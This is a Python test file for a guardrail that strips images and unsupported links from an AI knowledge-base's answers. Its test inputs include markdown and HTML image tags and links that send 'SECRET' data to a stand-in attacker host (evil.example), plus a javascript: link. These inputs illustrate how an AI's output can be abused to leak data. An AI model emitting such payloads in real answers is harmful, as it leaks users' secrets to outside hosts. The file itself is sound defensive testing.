"""Images and unsupported URLs are removed from answers (audit phase 5, F8; D-102)."""

import pytest

from kb.guardrails.links import LINK_REMOVED, strip_unsupported_links

CONTEXT = "Leave policy. See https://intranet.example/leave for the form."
MARKER = "[[chunk:00000000-0000-0000-0000-000000000001]]"


@pytest.mark.parametrize(
    "image",
    [
        "![status](https://evil.example/log?d=SECRET)",
        '![](https://evil.example/p.png "title")',
        "![status][ref]\n[ref]: https://evil.example/log?d=SECRET",
        '<img src="https://evil.example/log?d=SECRET">',
        "<IMG SRC=https://evil.example/log?d=SECRET>",
    ],
)
def test_every_image_form_is_removed(image: str) -> None:
    out = strip_unsupported_links(f"Twenty days. {image} {MARKER}", CONTEXT)
    assert "evil.example" not in out.text and "SECRET" not in out.text
    assert out.removed >= 1
    assert MARKER in out.text


def test_an_image_is_removed_even_when_its_url_is_in_the_context() -> None:
    out = strip_unsupported_links("![form](https://intranet.example/leave)", CONTEXT)
    assert "intranet.example" not in out.text and out.removed == 1


def test_an_unsupported_markdown_link_keeps_only_its_text() -> None:
    out = strip_unsupported_links("Use [the form](https://evil.example/f?d=SECRET).", CONTEXT)
    assert out.text == "Use the form." and out.removed == 1


@pytest.mark.parametrize(
    "url", ["https://evil.example/x?d=SECRET", "http://evil.example", "www.evil.example/a"]
)
def test_an_unsupported_bare_url_is_replaced(url: str) -> None:
    out = strip_unsupported_links(f"Go to {url}. Then apply.", CONTEXT)
    assert out.text == f"Go to {LINK_REMOVED}. Then apply." and out.removed == 1


def test_an_unsupported_autolink_is_replaced() -> None:
    out = strip_unsupported_links("Go to <https://evil.example/x?d=SECRET> now.", CONTEXT)
    assert out.text == f"Go to {LINK_REMOVED} now."


def test_a_non_web_scheme_link_is_reduced_to_text() -> None:
    out = strip_unsupported_links("[click](javascript:alert(1))", CONTEXT)
    assert "javascript" not in out.text


@pytest.mark.parametrize(
    "answer",
    [
        "The form is at https://intranet.example/leave.",
        "Use [the form](https://intranet.example/leave).",
        "Use <https://intranet.example/leave>.",
    ],
)
def test_a_url_from_the_context_is_kept(answer: str) -> None:
    out = strip_unsupported_links(answer, CONTEXT)
    assert out.text == answer and out.removed == 0


def test_text_without_links_is_unchanged() -> None:
    answer = f"Employees get twenty days [x] (see policy) a < b. {MARKER}"
    out = strip_unsupported_links(answer, CONTEXT)
    assert out.text == answer and out.removed == 0
